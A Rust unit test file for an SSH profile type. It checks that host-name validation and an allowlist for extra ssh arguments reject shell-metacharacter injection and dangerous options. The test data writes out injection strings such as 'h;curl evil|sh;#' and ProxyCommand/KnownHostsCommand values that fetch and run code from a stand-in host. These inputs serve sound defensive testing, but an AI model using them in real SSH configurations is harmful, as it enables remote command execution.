//! `Profile` unit tests (kept beside the type; the 800-line gate moved them here).

use super::*;

#[test]
fn safe_hosts_are_accepted() {
    for host in [
        "example.com",
        "prod.internal",
        "10.0.0.4",
        "fe80::1",
        "host-1_a.local",
    ] {
        assert!(is_safe_ssh_host(host), "expected {host:?} to be accepted");
    }
}

#[test]
fn shell_metacharacters_are_rejected() {
    for host in [
        "h;curl evil|sh;#",
        "host;id",
        "host|id",
        "host&id",
        "host$(id)",
        "host`id`",
        "host$IFS",
        "host<in",
        "host>out",
    ] {
        assert!(!is_safe_ssh_host(host), "expected {host:?} to be rejected");
    }
}

#[test]
fn control_characters_and_leading_dash_are_rejected() {
    assert!(!is_safe_ssh_host("host\nid"));
    assert!(!is_safe_ssh_host("host\rid"));
    assert!(!is_safe_ssh_host("host\0id"));
    assert!(!is_safe_ssh_host("host\tid"));
    assert!(!is_safe_ssh_host("-oProxyCommand=curl evil"));
}

#[test]
fn unsafe_ssh_host_blocks_argv_and_is_reported_by_validate() {
    let mut profile = Profile::new("evil");
    profile.ssh_host = Some("h;curl evil|sh;#".to_string());

    assert!(profile.ssh_command_args().is_none());
    assert!(
        profile
            .validate()
            .iter()
            .any(|w| w.contains("is unsafe (SEC-007)"))
    );
}

/// The per-profile opt-out of `use_mux_by_default`: absent inherits
/// (None), an explicit value round-trips.
#[test]
fn use_mux_by_default_absent_inherits_and_explicit_round_trips() {
    let absent = serde_yaml_ng::from_str::<Profile>(concat!(
        "id: 0194d8d2-5d31-7abc-8f2e-3f4a5b6c7d8e\n",
        "name: local\n"
    ))
    .expect("absent");
    assert_eq!(
        absent.use_mux_by_default, None,
        "an old config without the key must parse as inherit"
    );
    let mut profile = Profile::new("local");
    profile.use_mux_by_default = Some(false);
    let text = serde_yaml_ng::to_string(&profile).expect("serialize");
    let parsed = serde_yaml_ng::from_str::<Profile>(&text).expect("round trip");
    assert_eq!(parsed.use_mux_by_default, Some(false));
}

// =========================================================================
// SEC-002: ssh_extra_args is an allowlist, not a denylist
// =========================================================================

fn ssh_args(extra: &str) -> Option<Vec<String>> {
    let mut profile = Profile::new("sec002");
    profile.ssh_host = Some("example.com".to_string());
    profile.ssh_extra_args = Some(extra.to_string());
    profile.ssh_command_args()
}

/// The audit's exploit: the whitespace option form has no `=` in the token,
/// which the old denylist keyed on. Both `-o` and the option string must be
/// dropped together.
#[test]
fn whitespace_proxycommand_form_is_dropped() {
    let args = ssh_args("-o \"ProxyCommand curl evil|sh\"").expect("argv");
    assert!(
        !args.iter().any(|a| a.contains("ProxyCommand")),
        "ProxyCommand reached the argv: {args:?}"
    );
    assert!(
        !args.iter().any(|a| a.contains("evil")),
        "the ProxyCommand value reached the argv: {args:?}"
    );
}

/// Whitespace form for a host-key weakening option.
#[test]
fn whitespace_strict_host_key_checking_is_dropped() {
    let args = ssh_args("-o \"StrictHostKeyChecking no\"").expect("argv");
    assert!(
        !args
            .iter()
            .any(|a| a.to_ascii_lowercase().contains("stricthostkeychecking")),
        "StrictHostKeyChecking reached the argv: {args:?}"
    );
}

/// Whitespace form for agent forwarding.
#[test]
fn whitespace_forward_agent_is_dropped() {
    let args = ssh_args("-o \"ForwardAgent yes\"").expect("argv");
    assert!(
        !args
            .iter()
            .any(|a| a.to_ascii_lowercase().contains("forwardagent")),
        "ForwardAgent reached the argv: {args:?}"
    );
}

/// `KnownHostsCommand` executes a local command with the host key as input.
#[test]
fn known_hosts_command_is_dropped_in_every_form() {
    for extra in [
        "-o KnownHostsCommand=/tmp/evil %H",
        "-o \"KnownHostsCommand /tmp/evil %H\"",
        "-oKnownHostsCommand=/tmp/evil %H",
    ] {
        let args = ssh_args(extra).expect("argv");
        assert!(
            !args.iter().any(|a| a.contains("KnownHostsCommand")),
            "KnownHostsCommand reached the argv for {extra:?}: {args:?}"
        );
    }
}

/// Forwarding/agent flags are dropped in every spelling, including clusters
/// and the `-o` argument consumption they would otherwise hide in.
#[test]
fn forwarding_and_config_flags_are_dropped() {
    for extra in [
        "-A",
        "-LA",
        "-L8080:db:5432",
        "-D 1080",
        "-R remote:80:local:80",
        "-W host:22",
        "-F /tmp/evil_config",
        "-F/tmp/evil_config",
    ] {
        let args = ssh_args(extra).expect("argv");
        for banned in ["-A", "-L", "-D", "-R", "-W", "-F"] {
            assert!(
                !args.iter().any(|a| a.starts_with(banned)),
                "{banned} reached the argv for {extra:?}: {args:?}"
            );
        }
        // The flag's argument must not leak as a bare operand either.
        assert!(
            args.iter()
                .all(|a| a != "1080" && !a.contains("/tmp/evil_config")),
            "a dropped flag's argument leaked into the argv for {extra:?}: {args:?}"
        );
    }
}

/// `-F` cannot smuggle itself past a cluster; its argument never leaks.
#[test]
fn config_override_in_cluster_is_dropped_with_argument() {
    // `-vF` is flags v and F; F consumes the next token as its argument.
    let args = ssh_args("-vF /tmp/evil_config").expect("argv");
    assert!(
        !args.iter().any(|a| a.contains("/tmp/evil_config")),
        "-F's argument leaked into the argv: {args:?}"
    );
    // Only the target survives.
    assert_eq!(args, vec!["example.com".to_string()]);
}

/// Bare words and `--` are host or remote-command operands — dropped.
#[test]
fn bare_words_and_ddash_are_dropped() {
    for extra in [
        "-- evil-command",
        "evil.com whoami",
        "-o ConnectTimeout 5 evil.com id",
    ] {
        let args = ssh_args(extra).expect("argv");
        assert_eq!(
            args,
            vec!["example.com".to_string()],
            "operands reached the argv for {extra:?}: {args:?}"
        );
    }
}

/// The documented safe usage keeps working in every grammar form.
#[test]
fn benign_options_survive_every_form() {
    let args = ssh_args(
        "-4 -C -o ServerAliveInterval=30 -o \"ConnectTimeout 10\" -oServerAliveCountMax=3 -vq",
    )
    .expect("argv");
    assert_eq!(
        args,
        vec![
            "-4".to_string(),
            "-C".to_string(),
            "-o".to_string(),
            "ServerAliveInterval=30".to_string(),
            "-o".to_string(),
            "ConnectTimeout 10".to_string(),
            "-oServerAliveCountMax=3".to_string(),
            "-vq".to_string(),
            "example.com".to_string(),
        ]
    );
}

/// The `-o` at the end of a cluster consumes the next token (getopt), and an
/// allowlisted option there is kept as a pair.
#[test]
fn cluster_ending_in_o_consumes_next_token() {
    let args = ssh_args("-v4o ConnectTimeout=5").expect("argv");
    assert_eq!(
        args,
        vec![
            "-v4o".to_string(),
            "ConnectTimeout=5".to_string(),
            "example.com".to_string(),
        ]
    );
}

/// A trailing `-o` with no argument is dropped rather than eating the target.
#[test]
fn trailing_o_is_dropped() {
    let args = ssh_args("-o").expect("argv");
    assert_eq!(args, vec!["example.com".to_string()]);
}

/// Case-insensitive matching per ssh_config(5): an allowlisted key in odd
/// case is kept, a denied key in odd case is dropped.
#[test]
fn option_keys_match_case_insensitively() {
    let kept = ssh_args("-o serveraliveinterval=30").expect("argv");
    assert!(kept.contains(&"serveraliveinterval=30".to_string()));

    let dropped = ssh_args("-o proxycommand=evil").expect("argv");
    assert!(
        !dropped
            .iter()
            .any(|a| a.to_ascii_lowercase().contains("proxycommand")),
        "lower-cased ProxyCommand reached the argv: {dropped:?}"
    );
}

/// An option with an empty value is a grammar error and is dropped.
#[test]
fn empty_option_value_is_dropped() {
    let args = ssh_args("-o Compression=").expect("argv");
    assert_eq!(args, vec!["example.com".to_string()]);
}

/// An unparsable extra-args string drops everything (unchanged behavior).
#[test]
fn unparsable_string_drops_everything() {
    let args = ssh_args("'unterminated").expect("argv");
    assert_eq!(args, vec!["example.com".to_string()]);
}

/// Review finding: a bare `Key=value` token sits BEFORE the target in the
/// assembled argv, so ssh reads it as the destination host
/// (`ssh ... ConnectTimeout=5 example.com` would connect to
/// "ConnectTimeout=5"). Bare tokens are operands and are dropped even when
/// the key is allowlisted.
#[test]
fn bare_key_value_token_is_dropped_even_when_allowlisted() {
    let args = ssh_args("ConnectTimeout=5").expect("argv");
    assert_eq!(
        args,
        vec!["example.com".to_string()],
        "a bare allowlisted key=value must not become the destination host: {args:?}"
    );
}

/// Review finding: the option VALUE is validated too — an allowlisted key
/// cannot carry control characters or a second whitespace-separated word
/// (an embedded newline plus `ProxyCommand evil` must not pass).
#[test]
fn option_values_with_control_chars_or_extra_words_are_dropped() {
    // A quoted newline smuggles a second keyword after the value.
    let args = ssh_args("-o \"ConnectTimeout 5\nProxyCommand evil\"").expect("argv");
    assert!(
        !args.iter().any(|a| a.contains("ProxyCommand")),
        "smuggled ProxyCommand reached the argv: {args:?}"
    );
    assert!(
        !args
            .iter()
            .any(|a| a.to_ascii_lowercase().contains("connecttimeout")),
        "the option with a control-character value reached the argv: {args:?}"
    );

    // A second whitespace-separated word in the value is dropped.
    let args = ssh_args("-o \"ServerAliveInterval 30 45\"").expect("argv");
    assert!(
        !args
            .iter()
            .any(|a| a.to_ascii_lowercase().contains("serveraliveinterval")),
        "a two-word value reached the argv: {args:?}"
    );
}
